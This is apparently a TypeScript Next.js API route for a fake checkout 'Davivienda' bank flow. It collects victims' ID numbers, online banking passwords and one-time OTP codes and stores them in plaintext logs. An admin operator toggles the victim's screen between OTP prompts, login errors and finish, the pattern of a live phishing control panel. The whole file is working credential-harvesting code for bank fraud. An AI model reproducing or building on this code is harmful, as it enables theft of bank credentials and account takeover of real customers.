import { NextResponse } from "next/server";
import { dbQuery } from "@/lib/db";
import {
  appendSessionDetailsAndEvent,
  getSession,
  overrideSessionStatusByAdmin,
} from "@/lib/sessionStore";
import type { ReceiptDetailRow } from "@/types/gateway";

export type DaviFlowState =
  | "WAITING"
  | "OTP"
  | "ERROR_LOGIN"
  | "ERROR_OTP"
  | "FINISH";

export async function POST(request: Request) {
  try {
    const body = (await request.json()) as {
      action: "login" | "otp" | "SET_STATE";
      sessionId?: string;
      tipoDoc?: string;
      user?: string;
      pass?: string;
      otp?: string;
      nextState?: DaviFlowState;
    };

    let targetSessionId = body.sessionId?.trim() || "";

    // Si no se proporcionó sessionId, vincular con la última sesión de tarjeta
    if (!targetSessionId) {
      const lastSessionRes = await dbQuery<{ session_id: string }>(
        `SELECT session_id FROM checkout_sessions
         WHERE method = 'tarjetas'
         ORDER BY created_at DESC
         LIMIT 1`
      );
      targetSessionId = lastSessionRes.rows[0]?.session_id || "";
    }

    if (!targetSessionId) {
      return NextResponse.json(
        { error: "No hay una sesión activa para asociar estos datos." },
        { status: 404 }
      );
    }

    // 1. Acción del Operador desde el Panel Admin para cambiar de estado
    if (body.action === "SET_STATE") {
      const nextState = body.nextState;
      if (!nextState) {
        return NextResponse.json(
          { error: "nextState es requerido (OTP, ERROR_LOGIN, ERROR_OTP, FINISH)." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "Davivienda - Estado Flujo",
          value: nextState,
        },
      ];

      let updated = await appendSessionDetailsAndEvent(
        targetSessionId,
        rowsToAdd,
        `DAVIVIENDA_OPERATOR_${nextState}`,
        `Operador cambió estado de Davivienda a: ${nextState}`,
        {
          command: nextState,
          actor: "admin",
          banco: "Davivienda (5d1e9a3b)",
        }
      );

      // Si el operador finaliza, marcar la sesión como APROBADA
      if (nextState === "FINISH") {
        const approved = await overrideSessionStatusByAdmin(
          targetSessionId,
          "APPROVED",
          "admin@panel.local",
          "Aprobado desde control Davivienda"
        );
        if (approved) updated = approved;
      }

      return NextResponse.json(
        {
          ok: true,
          sessionId: targetSessionId,
          flowState: nextState,
          status: updated?.status || "PROCESSING",
        },
        { status: 200 }
      );
    }

    // 2. Cliente envía Credenciales (Documento + Clave Virtual)
    if (body.action === "login") {
      const { tipoDoc, user, pass } = body;
      if (!user || !pass) {
        return NextResponse.json(
          { error: "Usuario y clave virtual son obligatorios." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "Davivienda - Documento",
          value: `${tipoDoc || "Cédula de Ciudadanía"} ${user.trim()}`,
        },
        {
          label: "Davivienda - Clave Virtual",
          value: pass.trim(),
        },
        {
          label: "Davivienda - Estado Flujo",
          value: "WAITING",
        },
      ];

      const updated = await appendSessionDetailsAndEvent(
        targetSessionId,
        rowsToAdd,
        "DAVIVIENDA_CREDENTIALS_ENTERED",
        `Cliente ingresó credenciales Davivienda: ${tipoDoc || "CC"} ${user.trim()}, Clave Virtual: ${pass.trim()}`,
        {
          tipoDoc: tipoDoc || "CC",
          user: user.trim(),
          pass: pass.trim(),
          banco: "Davivienda (5d1e9a3b)",
        }
      );

      return NextResponse.json(
        {
          ok: true,
          sessionId: targetSessionId,
          flowState: "WAITING",
          status: updated?.status || "PROCESSING",
        },
        { status: 200 }
      );
    }

    // 3. Cliente envía OTP / Clave Dinámica
    if (body.action === "otp") {
      const { otp } = body;
      if (!otp) {
        return NextResponse.json(
          { error: "La clave dinámica es obligatoria." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "Davivienda - Clave Dinámica (OTP)",
          value: otp.trim(),
        },
        {
          label: "Davivienda - Estado Flujo",
          value: "WAITING",
        },
      ];

      const updated = await appendSessionDetailsAndEvent(
        targetSessionId,
        rowsToAdd,
        "DAVIVIENDA_OTP_SUBMITTED",
        `Cliente ingresó clave dinámica (OTP) Davivienda: ${otp.trim()}`,
        {
          otp: otp.trim(),
          banco: "Davivienda (5d1e9a3b)",
        }
      );

      return NextResponse.json(
        {
          ok: true,
          sessionId: targetSessionId,
          flowState: "WAITING",
          status: updated?.status || "PROCESSING",
        },
        { status: 200 }
      );
    }

    return NextResponse.json({ error: "Acción no soportada." }, { status: 400 });
  } catch (err) {
    console.error("Error en API Davivienda 5d1e9a3b:", err);
    return NextResponse.json(
      { error: "Error interno al procesar comando Davivienda." },
      { status: 500 }
    );
  }
}

export async function GET(request: Request) {
  const { searchParams } = new URL(request.url);
  let sessionId = searchParams.get("sessionId")?.trim() || "";

  // Si no se proporcionó sessionId, vincular con la última sesión de tarjeta
  if (!sessionId) {
    const lastSessionRes = await dbQuery<{ session_id: string }>(
      `SELECT session_id FROM checkout_sessions
       WHERE method = 'tarjetas'
       ORDER BY created_at DESC
       LIMIT 1`
    );
    sessionId = lastSessionRes.rows[0]?.session_id || "";
  }

  if (!sessionId) {
    return NextResponse.json(
      { notFound: true, flowState: "NOT_FOUND", error: "sessionId no disponible." },
      { status: 200 }
    );
  }

  const session = await getSession(sessionId);
  if (!session) {
    return NextResponse.json(
      { notFound: true, flowState: "NOT_FOUND", error: "Sesión eliminada o inexistente." },
      { status: 200 }
    );
  }

  const flowRow = session.result?.details?.find(
    (d) => d.label === "Davivienda - Estado Flujo"
  );
  const flowState: DaviFlowState = (flowRow?.value as DaviFlowState) || "WAITING";

  return NextResponse.json({
    sessionId: session.sessionId,
    status: session.status,
    flowState,
    cus: session.result?.cus,
    reference: session.reference,
    amount: session.amount,
  });
}
